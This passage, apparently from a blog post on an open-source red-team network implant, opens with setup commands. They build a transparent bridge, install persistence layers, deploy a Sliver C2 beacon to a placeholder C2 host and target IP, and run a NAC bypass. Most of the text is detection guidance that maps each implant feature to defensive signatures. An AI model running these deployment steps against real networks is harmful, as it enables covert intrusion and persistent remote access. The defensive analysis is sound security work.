# Configure the L2 bridge between eth0 and eth1
sudo ./software/setup/configure_bridge.sh

# Install systemd services and all persistence layers
sudo ./services/install.sh

# Activate everything
sudo reboot
```

### Sliver Deployment

The `deploy_sliver.sh` script automates generating and deploying the Sliver beacon binary:

```bash
./software/setup/deploy_sliver.sh generate           # interactive
./software/setup/deploy_sliver.sh generate-auto c2.example.com
./software/setup/deploy_sliver.sh deploy 192.168.1.100
./software/setup/deploy_sliver.sh full c2.example.com 192.168.1.100
```

### NAC Bypass Setup

The NAC bypass can be configured and monitored independently:

```bash
sudo ./software/setup/nac_bypass.sh setup
sudo ./software/setup/nac_bypass.sh status
```

After reboot, the C2 beacon starts automatically via the five persistence layers. No manual intervention required.

For development and testing without hardware, a local test server runs the cover identities on unprivileged ports:

```bash
python -m software.tests.test_server                  # Both covers
python -m software.tests.test_server --cover cisco     # Cisco only
python -m software.tests.test_server --cover printer   # HP only
```

The test server uses port 8080/8081 for HTTP and 15060 for SIP, so no root required.

## Detection and Defense

From a blue team perspective, inline implants are detectable if you know what to look for.

| Control | What It Does |
|---------|-------------|
| **802.1X with MACsec** | MACsec encrypts the link layer, so a passive bridge cannot read or inject traffic |
| **Port security** | Limit MAC addresses per port and alert on new MACs appearing downstream |
| **DHCP snooping** | Detect rogue DHCP or unexpected ARP patterns from the bridge |
| **Network device inventory** | Continuously scan for devices and flag anything not in the asset database |
| **PoE monitoring** | Watch for unexpected PoE power draw changes on switch ports |
| **Physical security** | Cable locks, locked patch panels, and regular physical audits of network closets |
| **TLS inspection** | Decrypt and inspect HTTPS C2 channels at the perimeter |
| **DNS monitoring** | Flag high entropy or high volume DNS queries that indicate DNS based C2 |
| **Proxy log review** | Correlate NTLM authentications with the workstation name and the process that opened the CONNECT tunnel |
| **Scan rate anomalies** | Slow, polite, evenly paced scans from a printer or phone are still scans |

The most effective countermeasure is MACsec (IEEE 802.1AE). It provides hop by hop encryption at Layer 2, which means a transparent bridge cannot decrypt, sniff, or inject traffic even if it sits physically inline. Combined with 802.1X-2010 (which mandates MACsec key agreement), the implant is reduced to a dumb cable passthrough that cannot interact with the network at all.

Two of the proxy and agent features change the picture. Egress proxy support means an authenticated corporate proxy is no longer a hard boundary, so proxy logs become a hunting ground rather than a wall: a CONNECT tunnel authenticated as a legitimate domain account but originating from a device that should never make outbound web requests is a strong signal. And the agent mode's forced scan rate limits — `nmap -T2 --max-rate 50` — are a reminder that volumetric thresholds miss patient scanning. A device that touches a thousand ports over seven minutes will not trip a rate based rule, but the *fact* that a VoIP phone is enumerating services at all should.

### What the Newer Features Look Like From the Defensive Side

Every feature above leaves a signature. Here is where each one shows, in roughly the order a defender is likely to meet them:

| Feature | What it looks like | Where to look |
|---------|-------------------|---------------|
| **Reverse SOCKS tunnel** | One long lived outbound connection to a single port, keep alive packets every 30 seconds, and traffic volumes that have nothing to do with a phone or a printer. Nothing ever listens on the implant, so port scanning the device finds it only through the next row | NetFlow on duration and byte count per endpoint; a session that outlives every browser tab on the floor |
| **gsocket leg** | A handshake to published GSRN relay addresses — recognizable, and already in threat reports — and a listening port on a device that should answer on none | Egress rules to known relay networks; one `nmap` of the access segment, where a printer answering on a high port is the finding |
| **Operator shell** | A pseudo terminal and an interactive shell as a child of a Python process on a device nobody logs into. Where the history guard could not hold, a shell history file on an appliance | Host telemetry on appliance-class devices; process trees with a PTY under an interpreter |
| **Listeners** | A forwarding host that answers the same body, same length and same banner to every request, on any path, with any token | Compare responses across paths; a service that never 404s is answering a template, and a JA3S fingerprint can separate stdlib TLS from the real server's |
| **DNS rescue** | A single TXT query with two long high entropy labels under a fixed marker label, emitted exactly once when everything else has failed | The one query is the hard case: alert on label entropy and on any query from a device whose normal pattern is a handful of names |
| **Way out, rung 2** | Proxy authentication from a device that should never browse; a service account that locks out; a captive portal POST replayed from the wrong source | Proxy auth logs by source device, lockout events correlated to a switch port |
| **Way out, rung 3** | A new wireless association, with a full DHCP exchange under a cover hostname, from a device that is wired only | Wireless controller association events; a client that appears on the radio and on a wired port at once |
| **Way out, rung 4** | A second MAC on a port that has only ever seen one, or the host's address originating from the wrong side of the cable | This is the one that port security already answers. Sticky MAC turns the detection into prevention, and it ends the implant's connectivity rather than reporting it |
| **The scout** | A device that scans for SSIDs at all, and a second promiscuous reader on an already busy bridge | Wireless scan activity from wired appliances; and the fact that it only starts once the device has lost its channel, which makes an outage worth correlating |

The useful pattern across all of them: this implant is at its loudest exactly when it is in trouble. A healthy drop box is a patient HTTPS beacon that looks like a printer phoning home. A drop box that has lost its channel scans the radio, replays credentials, associates with open networks and eventually takes the identity of the host behind it. If your monitoring treats a device going quiet as a non event, you miss the window in which it is easiest to find.


## Further Reading

- [TrashPandaPaws on GitHub](https://github.com/BenjiTrapp/TrashPandaPaws)
- [`docs/AGENT.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/AGENT.md) — the agent configuration guide with measured numbers
- [`docs/TUNNEL.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/TUNNEL.md) — the reverse SOCKS tunnel and the shell session, for operators
- [`docs/LISTENERS.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/LISTENERS.md) — the four listeners, the gsocket carrier, and what the relay costs
- [`docs/WAY_OUT.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/WAY_OUT.md) — the ladder, the scout, and the arithmetic
- [`docs/EGRESS_DECIDER.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/EGRESS_DECIDER.md) — the policy an implant may act on by itself
- [`docs/REDIRECTOR.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/REDIRECTOR.md) — putting a redirector in front of the team server
- [`docs/C2_DEMO.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/C2_DEMO.md) — the full operator GUI tour
- [`hardware/OPEN_QUESTIONS.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/hardware/OPEN_QUESTIONS.md) — what the PCB design rests on and what still needs measuring
- [Sliver C2 Framework](https://github.com/BishopFox/sliver)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [The Noise Protocol Framework](https://noiseprotocol.org/noise.html)
- [MITRE ATT&CK T1200 — Hardware Additions](https://attack.mitre.org/techniques/T1200/)
- [MITRE ATT&CK T1557 — Adversary in the Middle](https://attack.mitre.org/techniques/T1557/)
- [MITRE ATT&CK T1090.001 — Internal Proxy](https://attack.mitre.org/techniques/T1090/001/)
- [MITRE ATT&CK T1572 — Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
- [IEEE 802.1AE MACsec](https://standards.ieee.org/ieee/802.1AE/7438/)
- [RaccShells: Reverse Shells Made Simple](https://benjitrapp.github.io/2026/05/01/raccshell-generator.html)
- [RaccDrop: HTML Smuggling Made Simple](https://benjitrapp.github.io/2026/04/19/raccdrop-html-smuggling.html)
